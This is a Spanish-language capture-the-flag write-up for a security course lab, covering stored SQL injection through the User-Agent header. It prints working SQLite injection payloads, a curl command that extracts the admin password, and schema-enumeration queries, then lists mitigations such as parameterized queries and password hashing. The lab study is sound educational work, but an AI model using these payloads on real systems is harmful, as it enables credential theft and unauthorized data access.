![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-IX%20SQLi-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-Lab%20Logs-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-Stored%20SQLi%20via%20User--Agent-critical)

# 📋 Laboratorio "Logs" — Stored SQLi vía header User-Agent

> ℹ️ **Nota:** Entrega del **Módulo IX (SQL Injection)** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar). Challenge-id `21`. Estado: **Resuelto / Completado**.

---

## 🧠 Enunciado

> Una app ("Dominic") registra en `/logs` los **dispositivos** que acceden al sitio. Encontrá la forma de leer datos que no deberías y obtené la flag.

---

## 🔍 Análisis

La vista `/logs` muestra una tabla de **"Dispositivos"**. Ese "dispositivo" es el **`User-Agent`** del visitante, que el servidor guarda con un `INSERT` por cada request. El INSERT tiene **una sola columna de datos** (`device`); la fecha se setea automáticamente:

```sql
INSERT INTO logs (device) VALUES ('<User-Agent>')
```

El `User-Agent` se concatena sin sanitizar → **Stored SQLi** (de segundo orden): el payload se persiste al visitar, y se **evalúa/renderiza** al mostrar `/logs`.

### Detalle clave de la explotación
`fetch`/XHR del navegador **no permiten setear el header `User-Agent`** (es un header prohibido). Por eso el payload se envía con **`curl` desde Bash**, controlando el UA a voluntad.

---

## 💥 Explotación

Como es un INSERT de una columna, no hay UNION útil en la escritura: se inyecta con **concatenación SQLite** (`||`) dentro del propio valor, de modo que el string almacenado (y luego mostrado) contenga el resultado de una subconsulta:

```
User-Agent:  '||(SELECT password FROM users WHERE username='admin')||'
```

La query de inserción queda:

```sql
INSERT INTO logs (device) VALUES (''||(SELECT password FROM users WHERE username='admin')||'')
```

→ se guarda como "dispositivo" el **password del admin**. Request con curl:

```bash
curl -s 'https://chl-<uuid>-logs.softwareseguro.com.ar/' \
  --user-agent "'||(SELECT password FROM users WHERE username='admin')||'"
```

Luego se abre `/logs` en el navegador: en la tabla de dispositivos aparece el **flag** (= `users.password` del admin), un 32-hex. El navegador lo lee y lo extrae.

> Enumeración previa del esquema, también vía UA:
> `'||(SELECT group_concat(tbl_name) FROM sqlite_master WHERE type='table')||'`
> `'||(SELECT group_concat(name) FROM pragma_table_info('users'))||'`

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vector | **Stored SQLi** por el header **`User-Agent`** (INSERT en `logs.device`) |
| Herramienta | `curl --user-agent` (el navegador no deja setear UA) |
| Payload | `'||(SELECT password FROM users WHERE username='admin')||'` |
| Dónde está el flag | `users.password` del `admin`, reflejado en `/logs` |
| **Flag** | `‹32 hex — capturado en el solve; lab marcado Completado en la plataforma›` |

Juez: **válido** → laboratorio **Resuelto**. ✅

---

## 🔓 Vulnerabilidades

1. **Stored / second-order SQLi** (CWE-89) por concatenar el `User-Agent` en un `INSERT`.
2. **Confianza en un header controlable por el cliente** como dato "técnico" inofensivo.
3. **Exposición de credenciales**: `users.password` legible desde una vista de logs.

## 🛡️ Mitigación (.NET / buenas prácticas)

- **Parametrizar el INSERT** del log:
  ```csharp
  cmd.CommandText = "INSERT INTO Logs (Device) VALUES (@ua)";
  cmd.Parameters.Add("@ua", SqlDbType.NVarChar).Value = userAgent;
  ```
- Tratar **todo** header entrante (`User-Agent`, `Referer`, `X-Forwarded-For`, etc.) como **input no confiable**.
- **Output encoding** al renderizar logs (defensa en profundidad contra stored XSS además de SQLi).
- **No almacenar contraseñas en claro**: hash con algoritmo lento (bcrypt/Argon2); aunque haya SQLi, no debería leerse un secreto utilizable.
- **Mínimo privilegio** del usuario de BD.
